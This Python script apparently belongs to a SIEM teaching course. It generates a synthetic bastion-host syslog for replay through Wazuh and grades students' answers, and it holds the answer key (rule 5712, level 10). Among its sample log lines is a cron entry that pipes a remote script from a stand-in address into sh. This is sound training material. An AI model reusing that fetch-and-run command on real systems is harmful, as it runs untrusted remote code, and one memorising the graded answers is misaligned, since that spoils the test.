#!/usr/bin/env python3
"""Mission 14, task 9: two answers that only your running Wazuh can give (teaching scenario).

  live14.py make --seed N --out DIR      write DIR/bastion.log, a seeded log extract
  live14.py check DIR ANSWER.json        grade the "live" part of your answer

DIR/bastion.log is a made-up extract from the Linux host bastion01 on 2026-11-05: sshd,
PAM, cron and kernel lines in the ordinary syslog format. You replay it through your Wazuh
agent (Lesson 14.3, Try it Part 7) and read the result in the SIEM. Addresses come from the
documentation ranges 198.51.100.0/24 and 192.0.2.0/24. Standard library only. Nothing here
touches a real system."""
import argparse, json, os, random, sys
from datetime import datetime, timedelta

START = datetime(2026, 11, 5, 9, 0, 0)
STAFF = ['jlee', 'pwalsh', 'dana', 'jdoe', 'mpatel', 'tgray', 'rkhan', 'lnovak']
GUESSES = ['admin', 'oracle', 'test', 'ubuntu', 'postgres', 'git', 'deploy', 'ftpuser',
           'guest', 'backup', 'nagios', 'pi', 'support', 'jenkins', 'www', 'demo']
# Single lines Wazuh 4.14 raises an alert for (checked with wazuh-logtest on 4.14.5).
LOUD = [
    'sshd[{pid}]: error: maximum authentication attempts exceeded for root from {bad} port {port} ssh2 [preauth]',
    'sshd[{pid}]: Did not receive identification string from {bad} port {port}',
    'kernel: device eth0 entered promiscuous mode',
    'useradd[{pid}]: new user: name=svc-backup, UID=1002, GID=1002, home=/home/svc-backup, shell=/bin/bash, from=/dev/pts/0',
    'passwd[{pid}]: pam_unix(passwd:chauthtok): password changed for root',
    'su[{pid}]: pam_unix(su:auth): authentication failure; logname={user} uid=1001 euid=0 tty=/dev/pts/0 ruser={user} rhost=  user=root',
    'sshd[{pid}]: reverse mapping checking getaddrinfo for host.example [{bad}] failed - POSSIBLE BREAK-IN ATTEMPT!',
]
# Single lines Wazuh 4.14 raises NO alert for: no rule matches, or the rule's level is under 3.
QUIET = [
    'CRON[{pid}]: (root) CMD (curl -s http://{bad}/x.sh | sh)',
    'sshd[{pid}]: fatal: Unable to negotiate with {bad} port {port}: no matching key exchange method found. Their offer: diffie-hellman-group1-sha1 [preauth]',
    'sshd[{pid}]: Received disconnect from {bad} port {port}:11: Bye Bye [preauth]',
    'systemd[1]: auditd.service: Deactivated successfully.',
]

def build(seed):
    rng = random.Random(seed * 104729 + 14)
    bad = '198.51.100.%d' % rng.randint(10, 250)
    home = '192.0.2.%d' % rng.randint(10, 250)
    user = rng.choice(STAFF)
    events = []                                     # (seconds after START, text, kind)
    def add(sec, text, kind):
        pid, port = rng.randint(2000, 9999), rng.randint(32768, 60999)
        events.append((sec, text.format(pid=pid, port=port, bad=bad, user=user), kind))
    t = rng.randint(60, 600)
    for name in rng.sample(GUESSES, rng.randint(9, 14)):        # the guessing run, one address
        add(t, 'sshd[{pid}]: Failed password for invalid user %s from {bad} port {port} ssh2' % name, 'guess')
        t += rng.randint(1, 3)
    t = rng.randint(700, 1500)
    for _ in range(rng.randint(2, 5)):                          # a staff member mistypes, then gets in
        add(t, 'sshd[{pid}]: Failed password for {user} from %s port {port} ssh2' % home, 'typo')
        t += rng.randint(3, 9)
    add(t, 'sshd[{pid}]: Accepted password for {user} from %s port {port} ssh2' % home, 'login')
    for text in rng.sample(LOUD, 2):
        add(rng.randint(1600, 3400), text, 'loud')
    for text in rng.sample(QUIET, rng.randint(2, 3)):
        add(rng.randint(1600, 3400), text, 'quiet')
    events.sort(key=lambda e: e[0])                 # sorted() is stable: equal times keep their order
    lines = ['%s bastion01 %s' % ((START + timedelta(seconds=s)).strftime('%b %e %H:%M:%S'), text)
             for s, text, _ in events]
    quiet = [n for n, e in enumerate(events, 1) if e[2] == 'quiet']
    return {'lines': lines, 'bad': bad, 'quiet': quiet}

def make(seed, out):
    w = build(seed)
    os.makedirs(out, exist_ok=True)
    with open(os.path.join(out, 'bastion.log'), 'w') as f:
        f.write('\n'.join(w['lines']) + '\n')
    with open(os.path.join(out, 'live.json'), 'w') as f:
        json.dump({'seed': seed}, f)
    print('wrote %s: %d lines' % (os.path.join(out, 'bastion.log'), len(w['lines'])))

def check(state, answer_file):
    try:
        seed = json.load(open(os.path.join(state, 'live.json')))['seed']
        ans = json.load(open(answer_file))
    except (OSError, ValueError, KeyError, TypeError) as err:
        sys.exit('check: cannot read the state folder or the answer file (%s)' % err)
    live = ans.get('live') if isinstance(ans, dict) else None
    if not isinstance(live, dict):
        sys.exit('check: the answer file needs a "live" object, as task 9 shows')
    w = build(seed)
    problems = []
    def need(ok, text):
        if not ok:
            problems.append(text)
    need(str(live.get('top_rule')) == '5712', 'top_rule: %s is not the rule ID of the highest-level alert' % live.get('top_rule'))
    need(live.get('top_level') == 10, 'top_level: %s is not that alert\'s level' % live.get('top_level'))
    need(live.get('top_srcip') == w['bad'], 'top_srcip: %s is not the source address in that alert' % live.get('top_srcip'))
    got = live.get('no_alert_lines')
    need(isinstance(got, list) and all(type(n) is int for n in got) and sorted(got) == w['quiet'],
         'no_alert_lines: %s is not the list of bastion.log line numbers that raised no alert' % got)
    for p in problems:
        print('FAIL ' + p)
    print('PASS' if not problems else 'problems found: %d' % len(problems))
    return not problems

if __name__ == '__main__':
    p = argparse.ArgumentParser(description='Mission 14 task 9: the live SIEM part')
    sub = p.add_subparsers(dest='cmd', required=True)
    m = sub.add_parser('make')
    m.add_argument('--seed', type=int, required=True)
    m.add_argument('--out', required=True)
    c = sub.add_parser('check')
    c.add_argument('state')
    c.add_argument('answer')
    args = p.parse_args()
    if args.cmd == 'make':
        make(args.seed, args.out)
    else:
        sys.exit(0 if check(args.state, args.answer) else 1)
